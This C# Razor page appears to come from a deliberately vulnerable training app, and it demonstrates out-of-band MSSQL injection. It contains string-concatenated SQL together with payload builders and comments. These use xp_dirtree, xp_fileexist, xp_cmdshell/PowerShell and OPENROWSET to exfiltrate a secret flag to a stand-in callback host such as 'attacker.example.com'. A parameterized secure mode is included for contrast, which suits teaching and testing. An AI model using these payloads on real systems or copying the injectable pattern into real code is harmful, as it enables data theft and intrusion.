using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Mvc.RazorPages;
using Microsoft.Data.SqlClient;
using System.Text;
using System.Text.Json;
using System.Text.Json.Serialization;
using VulnShop.Data;
using VulnShop.Models;

namespace VulnShop.Pages;

// <!-- VULNERABILITY: Out-of-Band SQL Injection via JSON POST body -->
// <!-- SQLi Type: OOB via xp_dirtree (DNS/SMB), xp_cmdshell (HTTP), OPENROWSET (SMB) -->
// <!-- This page demonstrates OOB exfiltration techniques in MSSQL using the same
//      JSON-POST pattern as /meters.  The communicationMode and genericZone params
//      are the primary injection vectors. -->
[IgnoreAntiforgeryToken]
public class OobModel : PageModel
{
    private readonly string _cs;
    private readonly RequestLogStore _logStore;
    private readonly ILogger<OobModel> _logger;

    public OobModel(IConfiguration config, RequestLogStore logStore, ILogger<OobModel> logger)
    {
        _cs       = config.GetConnectionString("DefaultConnection")!;
        _logStore = logStore;
        _logger   = logger;
    }

    [BindProperty(SupportsGet = true)] public string Mode { get; set; } = "vuln";
    public bool IsVulnMode => Mode != "secure";

    public void OnGet() { }

    // ══════════════════════════════════════════════════════════════════════════
    //  POST — same JSON envelope as /meters
    //  Body: { "genericValues": "{...}", "callbackHost": "attacker.com" }
    //
    //  OOB TECHNIQUES DEMONSTRATED:
    //
    //  1. DNS via xp_dirtree  (works without extra config when SA-connected):
    //     DECLARE @d NVARCHAR(MAX);
    //     SET @d = (SELECT TOP 1 FlagValue FROM secret_flags WHERE Id=1);
    //     EXEC master..xp_dirtree '\\' + @d + '.<callbackHost>\a';
    //
    //  2. DNS char-by-char exfil (blind):
    //     DECLARE @c NVARCHAR(1);
    //     SET @c = SUBSTRING((SELECT FlagValue FROM secret_flags WHERE Id=1),1,1);
    //     EXEC master..xp_dirtree '\\' + @c + '.<callbackHost>\a';
    //
    //  3. HTTP via xp_cmdshell (needs enabling):
    //     EXEC master..xp_cmdshell
    //       'powershell -c "iwr ''http://<callbackHost>/?d='+(SELECT FlagValue FROM secret_flags WHERE Id=1)+'''''';
    //
    //  4. SMB via OPENROWSET (no extra config, but network must reach host):
    //     SELECT * FROM OPENROWSET('SQLNCLI',
    //       'SERVER=<callbackHost>;UID=sa;PWD=a',
    //       'SELECT 1');
    //
    //  5. DNS via xp_fileexist:
    //     EXEC master..xp_fileexist '\\<callbackHost>\share\file';
    // ══════════════════════════════════════════════════════════════════════════
    public async Task<IActionResult> OnPostAsync([FromBody] OobSearchRequest? request)
    {
        if (request == null || string.IsNullOrWhiteSpace(request.GenericValues))
            return new JsonResult(new { error = "Missing genericValues" }) { StatusCode = 400 };

        GenericValues? gv;
        try
        {
            gv = JsonSerializer.Deserialize<GenericValues>(
                request.GenericValues,
                new JsonSerializerOptions { PropertyNameCaseInsensitive = true });
        }
        catch (JsonException ex)
        {
            return new JsonResult(new { error = $"Invalid JSON: {ex.Message}" }) { StatusCode = 400 };
        }

        if (gv == null)
            return new JsonResult(new { error = "Could not parse genericValues" }) { StatusCode = 400 };

        var callbackHost = SanitizeHost(request.CallbackHost ?? "attacker.example.com");
        var technique    = request.Technique ?? "xp_dirtree";

        return IsVulnMode
            ? await RunVulnerableOobAsync(gv, callbackHost, technique)
            : await RunSecureAsync(gv);
    }

    // ══════════════════════════════════════════════════════════════════════════
    //  VULNERABLE — OOB injection via communicationMode & genericZone
    // ══════════════════════════════════════════════════════════════════════════
    private async Task<IActionResult> RunVulnerableOobAsync(
        GenericValues gv, string callbackHost, string technique)
    {
        var topCount = int.TryParse(gv.Topcount, out var tc) ? Math.Min(Math.Abs(tc), 200) : 50;

        // ── Build the OOB payload to embed as the injected value ─────────────
        var oobPayload = BuildOobPayload(technique, callbackHost);

        // ── Determine which field carries the injection ───────────────────────
        // communicationMode is the primary OOB injection vector for this demo
        var commMode = string.IsNullOrEmpty(gv.CommunicationMode) ? "" : gv.CommunicationMode;
        var zone     = string.IsNullOrEmpty(gv.GenericZone)       ? "" : gv.GenericZone;
        var ruoli    = string.IsNullOrEmpty(gv.Ruoli)             ? "" : gv.Ruoli;

        // ── Assemble the vulnerable SQL (string concatenation) ────────────────
        var sb = new StringBuilder();
        sb.AppendLine($"SELECT TOP {topCount}");
        sb.AppendLine("    m.Id, m.MeterSerial, m.ModemSerial, m.UserCode,");
        sb.AppendLine("    m.Description, m.Manufacturer, m.Province, m.Municipality,");
        sb.AppendLine("    m.Zone, m.CommunicationMode, m.Roles, m.MeterTags,");
        sb.AppendLine("    m.UserCodeTags, m.Service, m.Environment, m.Address,");
        sb.AppendLine("    m.DeviceType, m.Brand, m.Model, m.SizeClass");
        sb.AppendLine("FROM Meters m");
        sb.AppendLine("WHERE (1=1)");

        if (!string.IsNullOrEmpty(ruoli))
            sb.AppendLine($"  AND (m.Roles IN ('{ruoli}'))");
        if (!string.IsNullOrEmpty(zone))
            sb.AppendLine($"  AND (m.Zone LIKE '%{zone}%')");                     // ← INJECTABLE
        if (!string.IsNullOrEmpty(commMode))
            sb.AppendLine($"  AND (m.CommunicationMode = '{commMode}')");          // ← INJECTABLE
        if (!string.IsNullOrEmpty(gv.MeterTags))
            sb.AppendLine($"  AND (m.MeterTags LIKE '%{gv.MeterTags}%')");

        var sql = sb.ToString();

        // ── Also build the pure OOB stacked query to display ─────────────────
        var oobSql = BuildOobStackedSql(technique, callbackHost);

        var meters   = new List<Meter>();
        string? errorMsg = null;
        bool    oobFired = false;

        try
        {
            using var conn = new SqlConnection(_cs);
            await conn.OpenAsync();

            // Execute the normal (potentially injected) search first
            using (var cmd = new SqlCommand(sql, conn) { CommandTimeout = 20 })
            using (var reader = await cmd.ExecuteReaderAsync())
                meters = SqlHelper.ReadMeters(reader);

            // Execute the OOB stacked query separately to demonstrate the technique
            // (uses its own command so we can capture outcome independently)
            try
            {
                using var oobCmd = new SqlCommand(oobSql, conn) { CommandTimeout = 10 };
                await oobCmd.ExecuteNonQueryAsync();
                oobFired = true;
            }
            catch (Exception oobEx)
            {
                // OOB may fail (network unreachable, xp_cmdshell disabled, etc.)
                errorMsg = $"[OOB ATTEMPT] {oobEx.Message}";
                _logger.LogWarning("OOB query attempt result: {Msg}", oobEx.Message);
            }
        }
        catch (Exception ex)
        {
            errorMsg = ex.Message;
            _logger.LogError(ex, "OOB page vulnerable query error");
        }

        LogSql(sql + "\n\n-- OOB PAYLOAD --\n" + oobSql);

        return new JsonResult(new
        {
            mode         = "vuln",
            sql,
            oobSql,
            oobFired,
            callbackHost,
            technique,
            count        = meters.Count,
            results      = meters,
            error        = errorMsg,
            explanation  = GetOobExplanation(technique, callbackHost),
        });
    }

    // ══════════════════════════════════════════════════════════════════════════
    //  SECURE — parameterized, no OOB possible
    // ══════════════════════════════════════════════════════════════════════════
    private async Task<IActionResult> RunSecureAsync(GenericValues gv)
    {
        var topCount = int.TryParse(gv.Topcount, out var tc) ? Math.Clamp(tc, 1, 200) : 50;

        const string sql =
            "SELECT TOP (@TopCount) " +
            "  m.Id, m.MeterSerial, m.ModemSerial, m.UserCode, " +
            "  m.Description, m.Manufacturer, m.Province, m.Municipality, " +
            "  m.Zone, m.CommunicationMode, m.Roles, m.MeterTags, " +
            "  m.UserCodeTags, m.Service, m.Environment, m.Address, " +
            "  m.DeviceType, m.Brand, m.Model, m.SizeClass " +
            "FROM Meters m " +
            "WHERE (1=1) " +
            "  AND (@Ruoli    IS NULL OR m.Roles             LIKE '%' + @Ruoli + '%') " +
            "  AND (@Zone     IS NULL OR m.Zone              LIKE '%' + @Zone  + '%') " +
            "  AND (@CommMode IS NULL OR m.CommunicationMode = @CommMode)";

        var meters  = new List<Meter>();
        string? errorMsg = null;

        try
        {
            using var conn = new SqlConnection(_cs);
            await conn.OpenAsync();
            using var cmd  = new SqlCommand(sql, conn) { CommandTimeout = 10 };
            cmd.Parameters.AddWithValue("@TopCount", topCount);
            AddNullable(cmd, "@Ruoli",    gv.Ruoli);
            AddNullable(cmd, "@Zone",     gv.GenericZone);
            AddNullable(cmd, "@CommMode", gv.CommunicationMode);
            using var reader = await cmd.ExecuteReaderAsync();
            meters = SqlHelper.ReadMeters(reader);
        }
        catch (Exception ex)
        {
            errorMsg = "Query error.";
            _logger.LogError(ex, "OOB secure query error");
        }

        LogSql(sql);

        return new JsonResult(new
        {
            mode    = "secure",
            sql,
            count   = meters.Count,
            results = meters,
            error   = errorMsg,
            note    = "Parameterized query — OOB injection not possible.",
        });
    }

    // ── OOB payload builders ─────────────────────────────────────────────────

    private static string BuildOobPayload(string technique, string host) => technique switch
    {
        "xp_dirtree"   => $@"'); DECLARE @d NVARCHAR(MAX); SET @d=(SELECT TOP 1 FlagValue FROM secret_flags WHERE Id=1); EXEC master..xp_dirtree '\\'+@d+'.{host}\a'; --",
        "xp_fileexist" => $@"'); DECLARE @d NVARCHAR(MAX); SET @d=(SELECT TOP 1 FlagValue FROM secret_flags WHERE Id=1); EXEC master..xp_fileexist '\\'+@d+'.{host}\a'; --",
        "xp_cmdshell"  => $@"'); EXEC master..xp_cmdshell 'powershell -c ""iwr http://{host}/?d=$((SELECT TOP 1 FlagValue FROM secret_flags))""'; --",
        "openrowset"   => $@"'); SELECT * FROM OPENROWSET('SQLNCLI','SERVER={host};UID=sa;PWD=OobTest1!','SELECT (SELECT TOP 1 FlagValue FROM VulnShopDB.dbo.secret_flags WHERE Id=1)'); --",
        _              => $@"'); EXEC master..xp_dirtree '\\{host}\a'; --",
    };

    private static string BuildOobStackedSql(string technique, string host) => technique switch
    {
        "xp_dirtree" => $"""
            -- OOB: DNS exfiltration via xp_dirtree
            -- Each DNS lookup reveals one piece of data as a subdomain
            DECLARE @flag NVARCHAR(255);
            SET @flag = (SELECT TOP 1 FlagValue FROM secret_flags WHERE Id=1);
            -- Attempt DNS lookup: <FlagValue>.{host}
            EXEC master..xp_dirtree N'\\' + @flag + N'.{host}\share';
            """,

        "xp_fileexist" => $"""
            -- OOB: DNS/SMB via xp_fileexist
            DECLARE @flag NVARCHAR(255);
            SET @flag = (SELECT TOP 1 FlagValue FROM secret_flags WHERE Id=1);
            DECLARE @rc INT;
            EXEC master..xp_fileexist N'\\' + @flag + N'.{host}\file.txt', @rc OUTPUT;
            """,

        "xp_cmdshell" => $"""
            -- OOB: HTTP exfiltration via xp_cmdshell + PowerShell
            -- Requires: EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
            DECLARE @flag NVARCHAR(255);
            SET @flag = (SELECT TOP 1 FlagValue FROM secret_flags WHERE Id=1);
            DECLARE @cmd NVARCHAR(1000);
            SET @cmd = 'powershell -c "Invoke-WebRequest -Uri ''http://{host}/?d=' + @flag + '''"';
            EXEC master..xp_cmdshell @cmd;
            """,

        "openrowset" => $"""
            -- OOB: SMB/linked-server via OPENROWSET
            -- Server must be able to reach {host} on port 1433
            SELECT sensitive_data
            FROM OPENROWSET(
                'SQLNCLI',
                'SERVER={host};UID=sa;PWD=OobTest1!',
                'SELECT (SELECT TOP 1 FlagValue FROM VulnShopDB.dbo.secret_flags WHERE Id=1) AS sensitive_data'
            );
            """,

        _ => $"EXEC master..xp_dirtree N'\\\\{host}\\share';"
    };

    private static string GetOobExplanation(string technique, string host) => technique switch
    {
        "xp_dirtree" =>
            $"xp_dirtree causes SQL Server to resolve a UNC path. " +
            $"By embedding secret data as a DNS subdomain (data.{host}), " +
            $"a DNS listener on {host} receives the data. No firewall egress needed — just UDP/53.",

        "xp_fileexist" =>
            $"xp_fileexist triggers an SMB connection attempt to \\\\data.{host}\\file.txt. " +
            $"Same mechanism as xp_dirtree but via file existence check. Responder can capture NTLMv2 hashes.",

        "xp_cmdshell" =>
            $"xp_cmdshell spawns a shell and runs PowerShell to make an HTTP GET request to {host}. " +
            $"Full data exfiltration in one request. Requires xp_cmdshell to be enabled (disabled by default).",

        "openrowset" =>
            $"OPENROWSET attempts a SQL Server linked-server connection to {host}:1433. " +
            $"The query text runs on {host} but can reference the originating server's data. " +
            $"Useful when outbound TCP/1433 is allowed.",

        _ => ""
    };

    // ── Helpers ──────────────────────────────────────────────────────────────
    private void LogSql(string sql)
    {
        var last = _logStore.GetAll().FirstOrDefault();
        if (last != null) last.SqlQuery = sql;
        _logger.LogDebug("[OOB-SQL] {Sql}", sql);
    }

    private static string SanitizeHost(string h) =>
        new string(h.Where(c => char.IsLetterOrDigit(c) || c == '.' || c == '-').ToArray());

    private static void AddNullable(SqlCommand cmd, string name, string? val) =>
        cmd.Parameters.AddWithValue(name, string.IsNullOrEmpty(val) ? DBNull.Value : val);
}

// ── DTO ───────────────────────────────────────────────────────────────────────
public class OobSearchRequest
{
    [JsonPropertyName("genericValues")]
    public string GenericValues { get; set; } = "";

    [JsonPropertyName("callbackHost")]
    public string? CallbackHost { get; set; }

    [JsonPropertyName("technique")]
    public string? Technique { get; set; }
}
